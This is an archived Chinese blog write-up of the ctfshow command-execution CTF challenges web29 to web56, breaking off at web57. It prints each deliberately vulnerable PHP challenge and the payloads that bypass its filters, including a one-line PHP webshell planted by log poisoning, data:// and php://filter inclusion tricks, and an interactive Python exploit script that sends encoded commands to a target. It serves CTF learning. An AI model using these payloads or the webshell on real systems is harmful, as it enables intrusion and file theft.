---
title: ctfshow-web之命令执行 n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/1f30067a-60ea-48e6-8e15-1796874c4e91
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: '命令执行 web29 命令执行，需要严格的过滤 <?php /* # -*- coding: utf-8 -*- # @Author: h1xa # @Date: 2020-09-04 00:12:34 # @Last Modified
  by: h1xa # @Last Modified'
license: 版权归原作者所有
content_hash: sha256:9719848e21a2f783b663eb85e1b559162f2aac70ce276edb030ee1883150fe98
---

> **原文标题**：ctfshow-web之命令执行 n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/1f30067a-60ea-48e6-8e15-1796874c4e91>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 命令执行

## web29

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:26:48
# @email: [email protected]
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

### 语法

```
int preg_match ( string $pattern , string $subject [, array &$matches [, int $flags = 0 [, int $offset = 0 ]]] )
```

![image-20240717223721326](https://oss.n0o0b.com/img/202407172237379.png)

#### ![image-20240717222415930](https://oss.n0o0b.com/img/202407172224975.png)

> 注意`;`结尾

利用system()函数执行shell，利用`cat f*`绕过flag正则过滤，其中`f*`指f开头的文件

```payload
?c=system('cat f*');
```

![image-20240717220247131](https://oss.n0o0b.com/img/202407172202218.png)

## web30

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:42:26
# @email: [email protected]
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

过滤了`flag`、`system`和`php`

除了system函数，还可以用`passthru`、`shell_exec`

```payload
?c=echo passthru('ls');
```

![image-20240717225105086](https://oss.n0o0b.com/img/202407172251134.png)

shell_exec前需要用echo来回显

```payload
?c=echo shell_exec('cat f*');
```

![image-20240717230303560](https://oss.n0o0b.com/img/202407172303613.png)

ctfshow{17d927ad-bb1f-406f-b961-a6378cf6f8c2}

#### system、passthru、exec和shell_exec区别

简单来说，system与passthru类似，都会自动回显

exec和shell_exec则不会回显，而是以字符串的方式返回，其中shell_exec会将完整的输出以字符串的方式返回，而exec返回命令执行结果的最后一行内容

## web31

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:49:10
# @email: [email protected]
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

过滤了一堆，无伤大雅

#### 法一

```payload
?c=passthru("c\at%09f*");
```

`c\at`绕过cat过滤，其中`\`为转义字符，`\a`转义后仍为`a`

`%09`为URL编码，解码后为制表符(\t)，绕过空格

`f*`中`*`为通配符，匹配f开头的文件

#### 法二

```payload
?c=eval($_GET[1]);&1=echo`cat flag.php`;
```

利用eval函数构造传参执行，其中``作用同shell_exec

ctfshow{9e05f53e-babe-400b-986e-c41331322ae1}

## web32

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:56:31
# @email: [email protected]
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

`(`、`;`、`` ` ``都被过滤了，可以构造一个文件包含，伪协议拿到flag

```payload
?c=include%09$_GET[1]?>&1=php://filter/convert.base64-encode/resource=flag.php
```

`%09`代替空格，`?>`代替`;`

![image-20240718015207765](https://oss.n0o0b.com/img/202407180152857.png)

base64解码

![image-20240718015510848](https://oss.n0o0b.com/img/202407180155933.png)

ctfshow{158a10e2-f145-47bf-8495-4b4aadfe5ec7}

## web33

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 02:22:27
# @email: [email protected]
# @link: https://ctfer.com
*/
//
error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(|\"/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

同[web32](#web32)

ctfshow{d1e51e89-effb-4894-8c2b-92cfeddae19f}

## web34

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 04:21:29
# @email: [email protected]
# @link: https://ctfer.com
*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(|\:|\"/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

#### 法一

同[web32](#web32)

#### 法二

日志注入

通常，在每次web请求时，像nginx、apache等中间件都会在日志记录每次请求，在Linux中通常保存在/var/log/<中间件>/access.log中

确定是Nginx

![image-20240718191144399](https://oss.n0o0b.com/img/202407181911548.png)

由于php不解析<?php ?>以外的文本，在本题中可通过`/?c=include$_GET[1]?%3E&1=/var/log/nginx/access.log`查看

![image-20240718185452494](https://oss.n0o0b.com/img/202407181855338.png)

其中包含了每次请求的ip、时间、方式、路由、http头等

我们可以利用请求信息来注入一句话木马，然后再利用文件包含木马进行连接

```php
<?php @eval($_POST['cmd']);?>
```

然鹅，在路由放置木马会被编码，即使利用bp发包遇到空格也会400

![image-20240718190056378](https://oss.n0o0b.com/img/202407181900137.png)

但，我们可以在http头中进行注入

User-Agent头

![image-20240718190337904](https://oss.n0o0b.com/img/202407181903054.png)

或

Referer头

![image-20240718190344658](https://oss.n0o0b.com/img/202407181904500.png)

此时，再次查看日志

![image-20240718190530637](https://oss.n0o0b.com/img/202407181905294.png)

空空如也，别担心，说明已经成功注入到日志中了，被php解析掉了

现在可以用蚁剑连接到此

![image-20240718190735920](https://oss.n0o0b.com/img/202407181907154.png)

> 注意一定要改成http协议，或者在其他设置中勾选忽略https证书
>
> ![image-20240718190942400](https://oss.n0o0b.com/img/202407181909349.png)

然后就可以为所欲为了

![image-20240718191027979](https://oss.n0o0b.com/img/202407181910792.png)

ctfshow{96e8be64-787b-4d9c-a506-e720a8157ee8}

## web35

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 04:21:23
# @email: [email protected]
# @link: https://ctfer.com
*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(|\:|\"|\<|\=/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

同[web34](#web34)

## web36

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 04:21:16
# @email: [email protected]
# @link: https://ctfer.com
*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(|\:|\"|\<|\=|\/|[0-9]/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

同[web34](#web34)

```payload
/?c=include%09$_GET[a]?>&a=php://filter/convert.base64-encode/resource=flag.php
```

## web37

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 05:18:55
# @email: [email protected]
# @link: https://ctfer.com
*/

//flag in flag.php
error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag/i", $c)){
        include($c);
        echo $flag;

    }

}else{
    highlight_file(__FILE__);
}
```

#### 日志注入

Referer头改成一句话木马

![image-20240718194611133](https://oss.n0o0b.com/img/202407181946906.png)

蚁剑连接`?c=/var/log/nginx/access.log`，密码cmd

![image-20240718194518121](https://oss.n0o0b.com/img/202407181945912.png)

#### data伪协议

由于过滤了`flag`，base64加密`<?php system('cat flag.php');`构造data伪协议绕过

```
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZmxhZy5waHAnKTs=
```

![image-20240718200258812](https://oss.n0o0b.com/img/202407182003197.png)

ctfshow{01d32915-2dbb-44d7-95ad-8025e82d8d51}

## web38

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 05:23:36
# @email: [email protected]
# @link: https://ctfer.com
*/

//flag in flag.php
error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|php|file/i", $c)){
        include($c);
        echo $flag;

    }

}else{
    highlight_file(__FILE__);
}
```

同<web37>

ctfshow{cb1aec58-3812-4710-b0f1-3aa7348057f1}

## web39

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 06:13:21
# @email: [email protected]
# @link: https://ctfer.com
*/

//flag in flag.php
error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag/i", $c)){
        include($c.".php");
    }

}else{
    highlight_file(__FILE__);
}
```

屁股加了个`.php`，无伤大雅，`?>`闭合即可

```payload
?c=data://text/plain,<?php system('cat f*');?>
```

![image-20240718225237941](https://oss.n0o0b.com/img/202407182252113.png)

ctfshow{d60a23cc-a4a6-4a29-9ffe-e5b180ab2e11}

## web40

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 06:03:36
# @email: [email protected]
# @link: https://ctfer.com
*/

if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/[0-9]|\~|\`|\@|\#|\\$|\%|\^|\&|\*|\（|\）|\-|\=|\+|\{|\[|\]|\}|\:|\'|\"|\,|\<|\.|\>|\/|\?|\\\\/i", $c)){
        eval($c);
    }

}else{
    highlight_file(__FILE__);
}
```

符号都被过滤了，无参数绕过

方法太多了，举两种

#### 法一

```payload
?c=eval(next(pos(get_defined_vars())));&1=system('cat flag.php');
```

##### get_defined_vars()

返回一个包含所有已定义变量列表的多维数组，这些变量包括环境变量、服务器变量和用户定义的变量。

![image-20240718235812969](https://oss.n0o0b.com/img/202407182358689.png)

##### pos()

同current()，返回数组中的单元，默认取第一个值。

##### next()

将内部指针指向数组中的下一个元素，并输出

`next(pos(get_defined_vars()))`相当于在`get_defined_vars()`结果取出第一个值——`_GET`数组，此时指针在`_GET`数组中第一个单元上，即`c : eval(next(pos(get_defined_vars())));&1=system('cat flag.php');`,再移动指针到下一位，即get传入的第二的参数`1 : system('cat flag.php');`，最终，返回`system('cat flag.php');`

#### 法二

```payload
highlight_file(next(array_reverse(scandir(current(localeconv())))));
```

![image-20240719001201439](https://oss.n0o0b.com/img/202407190012187.png)

##### localeconv()

可以发现`localeconv()`返回的数组第一个元素值为`.`，可以利用该字符遍历当前目录

![image-20240719002900148](https://oss.n0o0b.com/img/202407190029897.png)

##### scandir()

将返回当前目录中的所有文件和目录的列表。返回的结果是一个数组，其中包含当前目录下的所有文件和目录名称

![image-20240719010600867](https://oss.n0o0b.com/img/202407190106924.png)

##### array_reverse

字面意思，反转数组

![image-20240719010509999](https://oss.n0o0b.com/img/202407190105129.png)

## web41

> 过滤不严，命令执行

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: 羽
# @Date:   2020-09-05 20:31:22
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:40:07
# @email: [email protected]
# @link: https://ctf.show

*/

if(isset($_POST['c'])){
    $c = $_POST['c'];
if(!preg_match('/[0-9]|[a-z]|\^|\+|\~|\$|\[|\]|\{|\}|\&|\-/i', $c)){
        eval("echo($c);");
    }
}else{
    highlight_file(__FILE__);
}
?>
```

发现字母数字和大部分符号都被过滤了，但`|`未过滤，可以利用该符号进行或运算，之前做过异或运算(`^`)的题，用的羽师傅的脚本，这次再用一次羽师傅的或运算脚本

```php
<?php
$myfile = fopen("rce_or.txt", "w");
$contents="";
for ($i=0; $i < 256; $i++) {
	for ($j=0; $j <256 ; $j++) {

		if($i<16){
			$hex_i='0'.dechex($i);
		}
		else{
			$hex_i=dechex($i);
		}
		if($j<16){
			$hex_j='0'.dechex($j);
		}
		else{
			$hex_j=dechex($j);
		}
		$preg = '/[0-9]|[a-z]|\^|\+|\~|\$|\[|\]|\{|\}|\&|\-/i';//改成对应过滤正则
		if(preg_match($preg , hex2bin($hex_i))||preg_match($preg , hex2bin($hex_j))){
					echo "";
    }

		else{
		$a='%'.$hex_i;
		$b='%'.$hex_j;
		$c=(urldecode($a)|urldecode($b));
		if (ord($c)>=32&ord($c)<=126) {
			$contents=$contents.$c." ".$a." ".$b."\n";
		}
	}

}
}
fwrite($myfile,$contents);
fclose($myfile);
```

```python
# -*- coding: utf-8 -*-
import requests
import urllib
from sys import *
import os
from urllib.parse import quote

os.system("php rce_or.php")  # 没有将php写入环境变量需手动运行
if (len(argv) != 2):
    print("=" * 50)
    print('USER：python exp.py <url>')
    print("eg：  python exp.py http://ctf.show/")
    print("=" * 50)
    exit(0)
url = argv[1]

def action(arg):
    s1 = ""
    s2 = ""
    for i in arg:
        f = open("rce_or.txt", "r")
        while True:
            t = f.readline()
            if t == "":
                break
            if t[0] == i:
                # print(i)
                s1 += t[2:5]
                s2 += t[6:9]
                break
        f.close()
    output = "(\"" + s1 + "\"|\"" + s2 + "\")"
    return (output)

while True:
    param = action(input("\n[+] your function：")) + action(input("[+] your command："))
    data = {
        'c': urllib.parse.unquote(param)
    }
    print(param)	//该处输出编码前数据
    r = requests.post(url, data=data)
    print("\n[*] result:\n" + r.text)
```

先根据题目过滤修改php代码中的正则表达式，再用此php代码生成可用字符集`rce_or.txt`，再终端运行

> 倘若配好php系统环境变量，改完正则后直接运行以下脚本即可

```cmd
python exp.py [url]
```

然后填入`function`和`command`即可

![image-20240719233108122](https://oss.n0o0b.com/img/202407192331760.png)

ctfshow{6ef78934-18a8-4d8f-bde9-2bdbb1be810c}

> 此脚本仅针对该题，倘若改成GET传参或嵌套函数利用等，利用或修改如下
>
> ```python
> param = action(input("\n[+] your function：")) + action(input("[+] your command："))
> ```
>
> 手动传参即可

## web42

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 20:51:55
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    system($c." >/dev/null 2>&1");
}else{
    highlight_file(__FILE__);
}
```

发现传参后面跟了一串`>/dev/null 2>&1`，意思是将标准输出和错误输出全部重定向到/dev/null中，通俗讲，就是吧输出给你扔了，但问题不大，注释掉即可，linux中`#`后为注释，但`ls #`为何无结果呢？

原因是在url中`#`表示书签，不进行转义，解决办法强行转义成%23即可，或者用`;`、`%0a`(换行符)隔断也可

```payload
?c=cat f* %23
```

![image-20240720000927338](https://oss.n0o0b.com/img/202407200009303.png)

ctfshow{e37535d4-09b3-4df4-83a7-92e94589a094}

## web43

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:32:51
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

如图

![image-20240720001231478](https://oss.n0o0b.com/img/202407200012484.png)

ctfshow{4356c844-959e-4bf5-9d8c-b962db2c4ef8}

## web44

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:32:01
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/;|cat|flag/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

如图

![image-20240720001506784](https://oss.n0o0b.com/img/202407200015323.png)

ctfshow{1fcea7b9-b0ef-4498-b332-8a606c62af03}

> 前面没提到cat被过滤这个问题，这里说一下吧
>
> cat类似命令：
>
> cat 由第一行开始显示档案内容
>
> tac 倒过来的cat，输出也是倒着的(行)
>
> more 按页显示档案内容
>
> less 与 more 类似，但是比 more 更好的是，他可以往前翻页！
>
> head 输出头几行
>
> tail 输出尾巴几行
>
> nl 输出行号+内容
>
> od 以二进制输出
>
> strings
>
> uniq -c
>
> bash -v
>
> rev 反转
>
> *type* windows中查看文件内容

## web45

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:35:34
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| /i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

空格被过滤，用`%0a`(制表符)或`${IFS}`或`<>`或`<`或`||`代替即可

![image-20240720005607143](https://oss.n0o0b.com/img/202407200056462.png)

## web46

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:50:19
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

心情好，多写几种解

`[a-z]`： `a`到`z`任意字符

```payload1
?c=tac%09f[a-z]ag.php%0a
```

`?`：任意字符

```payload2
?c=tac%09????????%0a
```

`` `ls` ``：执行ls后结果

```payload3
?c=tac%09`ls`%0a
```

## web47

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:59:23
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

[web44](#web44)讲得几种代替cat的用法都被pass了(其实tac没有)

介绍几种新方法：

#### 0x00 /转义

```payload
?c=ca\t%09fl\ag.php%0a
```

![image-20240720011723110](https://oss.n0o0b.com/img/202502162245709.png)

#### 0x01 ‘’

```payload
?c=ca''t%09fl''ag.php%0a
```

#### ~~0x02 空变量绕过~~

```payload
?c=ca$@t%[email protected]%0a
```

> $被过滤了

#### ······

怎么骚怎么来

ctfshow{89d9b1be-6329-4f24-80b1-21e8b0e4c06b}

## web48

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:06:20
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

怎么还不禁tac😠

```payload
?c=tac%09f\lag.php%0a
```

![image-20240720014014919](https://oss.n0o0b.com/img/202407200140231.png)

ctfshow{40cf348b-1af9-4b6e-9b53-1d623bc69881}

## web49

> 命令执行，需要严格的过滤

```pho
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:22:43
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`|\%/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

禁%没啥用，在进过滤之前就当url解码掉了

![image-20240720014827456](https://oss.n0o0b.com/img/202407200148552.png)

```payload
?c=tac%09f\lag.php%0a
```

ctfshow{09546ade-e018-4630-8a31-2f61dda7e39e}

## web50

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:32:47
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`|\%|\x09|\x26/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

同上

```payload
?c=tac<fla\g.php||
```

ctfshow{f9cd4d96-c371-4e93-b41d-e04159e26aae}

## web51

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:42:52
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|tac|awk|strings|od|curl|\`|\%|\x09|\x26/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

```payload
?c=nl<f''lag.php||
```

flag.php内容重定向到nl输出

![image-20240720121306250](https://oss.n0o0b.com/img/202407201213488.png)

## web52

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:50:30
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\*|more|less|head|sort|tail|sed|cut|tac|awk|strings|od|curl|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

```payload
?c=ca''t${IFS}/fl''ag||
```

![image-20240720122700280](https://oss.n0o0b.com/img/202407201227419.png)

## web53

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 18:21:02
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\*|more|wget|less|head|sort|tail|sed|cut|tac|awk|strings|od|curl|\`|\%|\x09|\x26|\>|\</i", $c)){
        echo($c);
        $d = system($c);
        echo "<br>".$d;
    }else{
        echo 'no';
    }
}else{
    highlight_file(__FILE__);
}
```

```payload
?c=ca''t${IFS}fla''g.php
```

![image-20240720181430380](https://oss.n0o0b.com/img/202407201814646.png)

## web54

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Lazzaro
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 19:43:42
# @email: [email protected]
# @link: https://ctfer.com

*/

if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|.*c.*a.*t.*|.*f.*l.*a.*g.*| |[0-9]|\*|.*m.*o.*r.*e.*|.*w.*g.*e.*t.*|.*l.*e.*s.*s.*|.*h.*e.*a.*d.*|.*s.*o.*r.*t.*|.*t.*a.*i.*l.*|.*s.*e.*d.*|.*c.*u.*t.*|.*t.*a.*c.*|.*a.*w.*k.*|.*s.*t.*r.*i.*n.*g.*s.*|.*o.*d.*|.*c.*u.*r.*l.*|.*n.*l.*|.*s.*c.*p.*|.*r.*m.*|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

新骚姿势，cp易名复制到当前目录下，直接download下来

```payload
?c=cp${IFS}f?ag.php${IFS}./a
/a
```

![image-20240720182325924](https://oss.n0o0b.com/img/202407201823988.png)

ctfshow{3c0e594f-fa85-48d1-996f-b7e38dfabd34}

## web55

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Lazzaro
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 20:03:51
# @email: [email protected]
# @link: https://ctfer.com

*/

// 你们在炫技吗？
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|[a-z]|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

大小写全被过滤了，数字空格没有被过滤，新姿势，八进制绕过，在Linux中`$'\141'`会将`\141`以八进制形式转义成对应十进制ascii码字符

![image-20240720184135358](https://oss.n0o0b.com/img/202407201841254.png)

```unencode
?c=$'cat' $'flag.php'
```

将`''`中字符转为八进制ascii码

```payload
?c=$'\143\141\164' $'\146\154\141\147\56\160\150\160'
```

ctfshow{2836cc15-16d4-4153-bfbe-74d130f91405}

## web56

> 命令执行，需要严格的过滤

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Lazzaro
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 22:02:47
# @email: [email protected]
# @link: https://ctfer.com

*/

// 你们在炫技吗？
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|[a-z]|[0-9]|\\$|\(|\{|\'|\"|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

> 先附上p神的[无字母数字webshell之提高篇 | 离别歌 (leavesongs.com)](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum-advanced.html)

很经典的题了，无字母数字RCE，倘若是eval函数还可以取反什么的，system可操作的空间就很少了，只能用符号与shell交互

然鹅

在linux中`.`相当于`source`指令，可以执行`.sh`脚本

在php中，post上传文件会在/tmp目录下生成一个`php??????`临时文件(`?`为随机大小写字母)，在请求结束之后，该临时文件才会被清除

这样，就可以构造一个请求利用`.`执行上传的临时文件，如`. /???/?????????`

然鹅

`/???/?????????`通配的文件不止一个，无法指定执行

![image-20240720235454325](https://oss.n0o0b.com/img/202407202354193.png)

不过，可以发现我们上传的临时文件是随机大小写混合，而其他文件均为小写，我们只要让某位置指定为大写，当回赌狗即可，可字母全被ban了，如何指定为大写呢

![image-20240720235924718](https://oss.n0o0b.com/img/202407202359356.png)

利用glob通配符，`[@-[]`，覆盖所有大写字母

于是，强行构造一个post上传执行脚本的文件

```payload
POST ?c=.+/???/????????[@-[] HTTP/1.1
Host: 127.0.0.1
Content-Type: multipart/form-data; boundary=---------------------------22
Content-Length: 192

-----------------------------22
Content-Disposition: form-data; name="file"; filename="sh"
Content-Type: application/octet-stream

#!/bin/sh
cat index.php
-----------------------------22
```

剩下的就当赌狗了

![image-20240721000808048](https://oss.n0o0b.com/img/202407210008267.png)

ctfshow{e4fce030-bfcc-4f29-8cff-625f52bf3bc9}

## web57

> 命令执行，需要严格的过滤，已测试，可绕

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
